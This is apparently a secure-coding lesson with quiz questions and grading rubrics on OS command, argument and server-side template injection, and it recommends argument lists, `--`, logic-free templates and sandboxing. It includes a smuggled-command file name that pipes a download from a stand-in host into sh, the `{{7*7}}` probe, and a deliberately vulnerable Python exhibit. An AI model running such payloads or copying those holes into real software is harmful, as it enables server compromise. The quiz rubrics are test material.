---
title: Command and template injection
level: intermediate
needs: [injection.sql-injection]
summary: |
  Applications also hand text to shells and template engines, and both will run what they are given. Command injection happens
  when user text reaches a shell, and argument injection when it reaches a program as an option. Template injection happens when
  a user can write the template itself instead of filling it in. Avoid the shell, pass arguments as a list, keep templates
  fixed, and isolate the features that cannot do without.
sheets: [OS_Command_Injection_Defense_Cheat_Sheet.md, Server_Side_Template_Injection_Prevention_Cheat_Sheet.md, Injection_Prevention_Cheat_Sheet.md]
resources:
  - {title: "OS command injection, with labs", url: "https://portswigger.net/web-security/os-command-injection", type: lab, source: PortSwigger}
  - {title: "Server-side template injection, with labs", url: "https://portswigger.net/web-security/server-side-template-injection", type: lab, source: PortSwigger}
  - {title: "subprocess, security considerations", url: "https://docs.python.org/3/library/subprocess.html#security-considerations", type: doc, source: Python}
opener: >-
  An application makes small preview images by running a program called convert on the file you upload. The file's name is part of the
  command. What could you name your file to make trouble?
ideas:
  - id: shell-reads-punctuation
    title: What a shell does with punctuation
    idea: >-
      A shell treats characters like ; | & $ and backticks as instructions. If a file name contains them, the shell starts a
      second command.
  - id: no-shell-needed
    title: How to run a program safely
    idea: >-
      Start the program directly and pass its arguments as a list. Without a shell, punctuation means nothing. Better still, use a
      library and run no program at all.
  - id: arguments-can-bite
    title: Trouble without a shell
    idea: >-
      A value that begins with a dash may be read as an option, and some options write files or run programs. Put -- before
      values where the program knows it, and check the value's form.
  - id: template-or-value
    title: The line in template engines
    idea: >-
      Filling a value into a fixed template is safe. Letting users write the template lets them run code on the server, since
      most engines can reach the objects of the language beneath.
  - id: box-what-remains
    title: When users must supply code
    idea: >-
      Choose a language with no power, such as templates without logic. If that is not enough, run it in a throwaway environment
      without secrets or network. A sandbox inside the engine alone has often been escaped.
checks:
  - q: Why is a list of arguments safer than one command string?
    a: The program is started directly, and no shell reads the text, so characters such as ; and | have no special meaning.
  - q: How do people test for template injection?
    a: They enter a small calculation such as {{7*7}} and see whether the page shows 49.
boss:
  questions:
    - ideas: [shell-reads-punctuation, no-shell-needed]
      q: >-
        A network tool on a website runs `ping` with the address you enter. Show how someone gets to run their own command, and give two fixes,
        the better one first.
      rubric:
        - An address such as 8.8.8.8; followed by a command makes the shell run both
        - Do it without an outside program, through a library, if that is possible
        - Otherwise start the program directly with a list of arguments and no shell
        - Checking that the value is an IP address is a good second layer
      followups:
        - The page shows no output. How would an attacker still know that it worked?
    - ideas: [arguments-can-bite]
      q: >-
        A service clones a repository from an address the user gives. It uses a list of arguments and no shell. Explain what can still go wrong.
      rubric:
        - A value that starts with a dash is taken as an option by the program
        - Some options, or unusual address forms, make the program run commands or read local files
        - Accept only addresses of the expected form, such as https and known hosts
        - Put -- before the value, and turn off features of the program that are not needed
      followups:
        - Name another everyday program with dangerous options.
    - ideas: [template-or-value, box-what-remains]
      q: >-
        Marketing wants customers to design their own emails, with placeholders for names. An engineer suggests giving them the same template
        engine the website uses. What do you think?
      rubric:
        - Customers would be writing templates that run on the server, which is code execution in most engines
        - Use an engine without logic, or plain replacement of a fixed list of placeholders
        - Pass only the values that the mail needs, not whole objects
        - If more power is needed, render in an isolated place without secrets
      followups:
        - The engine has a sandbox mode. Does that change your answer?
    - ideas: [box-what-remains, no-shell-needed]
      q: >-
        Your product converts uploaded documents with a large old program that has had many security holes. You cannot replace it. How do you run it?
      rubric:
        - In a separate container or function, with no credentials and no network
        - As a user without rights, with a read-only system and one scratch folder that is thrown away
        - With limits on time, memory and output size
        - Kept up to date, with only the needed formats switched on
      followups:
        - What does an attacker have after breaking into that program?
    - move: spot
      ideas: [shell-reads-punctuation, template-or-value, no-shell-needed]
      q: >-
        Mark the lines where text from a user could be executed on this server.
      exhibit:
        title: documents/tasks.py
        language: python
        text: |
          WELCOME = Template("Hello {{ name }}, your visit is on {{ day }}.")

          def welcome(patient, day):
              return WELCOME.render(name=patient.name, day=day)

          def reminder(clinic, patient):
              # Clinics write their own reminder text in the settings.
              return Template(clinic.reminder_text).render(patient=patient, clinic=clinic)

          def thumbnail(upload):
              source = save(upload, name=uuid4().hex)
              run(["convert", "--", source, f"{source}.png"], check=True, timeout=20)
              return f"{source}.png"

          def archive(clinic, title):
              folder = f"/data/{clinic.id}"
              run(f"tar czf '/exports/{title}.tgz' {folder}", shell=True, check=True)
      problems:
        - find: 'return Template(clinic.reminder_text).render(patient=patient, clinic=clinic)'
          why: >-
            The clinic writes the template itself, so it can write expressions the engine runs on the server. In `welcome`, the
            template is fixed and the name is only a value.
        - find: |-
            run(f"tar czf '/exports/{title}.tgz' {folder}", shell=True, check=True)
          why: >-
            The title goes into a shell command. The quotation marks around it do not help, since a title can contain one too. Use
            a list without a shell, and choose the file name yourself.
    - ideas: [template-or-value, shell-reads-punctuation, no-shell-needed]
      q: >-
        You join a team and want to know within a day where user text could reach a shell or a template engine. How do you search, and how do you
        keep new cases out?
      rubric:
        - Search for functions that start programs, with special attention to shell options and strings built nearby
        - Search for places where a template is built from a variable instead of a file
        - Follow each value back to where it came from, stored data included
        - Add a rule to the automatic checks and offer one safe helper function to use instead
      followups:
        - A finding turns out to be harmless today. Do you leave it?
---

## More interpreters

SQL is one language that a program sends to an interpreter. There are others. A **shell** runs commands, and a **template engine** fills in pages. Mix a stranger's text into either, and the mistake is the same as before, only the prize is bigger: they are running code on your server.

## The shell

```python
os.system("convert " + filename + " preview.png")
```

A shell reads punctuation as instructions. With a file called `cat.jpg; curl evil.example/x | sh`, it runs `convert`, and then it fetches and runs whatever the attacker likes. So do `|`, `&`, `$( )`, backticks and line breaks.

Quotation marks around the value do not solve it. The value can contain quotation marks too.

### Better, in this order

1. **No program at all.** Most jobs have a library: images, archives, DNS lookups, mail.
2. **A list, without a shell.**
   ```python
   subprocess.run(["convert", filename, "preview.png"])
   ```
   Nothing reads the punctuation. The semicolon is part of an odd file name.
3. **Your own names.** Save uploads under a random name that you chose. Then the user's text is not there in the first place.

### Without a shell, still careful

Programs have options. If a value begins with a dash, the program may take it for one, and some options are powerful: `tar` can run a program at checkpoints, and `curl` can write files. This is **argument injection**.

- Put `--` before values, if the program understands it. It means "no more options from here".
- Check the form. An address starts with `https://`. A number is a number.

## Templates

A template is text with gaps:

```python
Template("Hello {{ name }}").render(name=user_name)     # the user fills a gap
Template("Hello " + user_name).render()                 # the user writes the template
```

The first is safe. If the name is `{{ 7*7 }}`, the page shows exactly that. In the second, the engine calculates, and the page shows `49`. That is the usual test.

From `49` it is often a short way to everything. Engines such as Jinja2, Twig or Freemarker can reach the objects of the language underneath, and from there files and commands.

It is rarely done by accident. It arrives as a feature: "let customers write their own emails". Then:

- Take an engine **without logic**, or replace a fixed list of placeholders yourself.
- Hand over **only the values** needed. Pass a whole `user` object, and the template can read every field in it.
- Do not rely on the engine's sandbox alone. Such sandboxes have been escaped many times.

## Boxing what remains

Some things have to run: a converter with a long history of flaws, a customer's own script. Then assume that it will be taken over, and make sure that this is boring:

| Take away | So that |
|---|---|
| Credentials | There is nothing to steal |
| Network | Nothing can be sent out, and nothing inside can be reached |
| Rights and writable folders | It cannot settle in |
| Time and memory | It cannot stop the rest |
| Its life after the job | The next customer gets a clean one |

## In a review

1. Which functions start programs? Is there a shell involved?
2. Does any value from outside stand where an option could stand?
3. Is any template built from a variable?
4. If the converter were taken over right now, what could it reach?
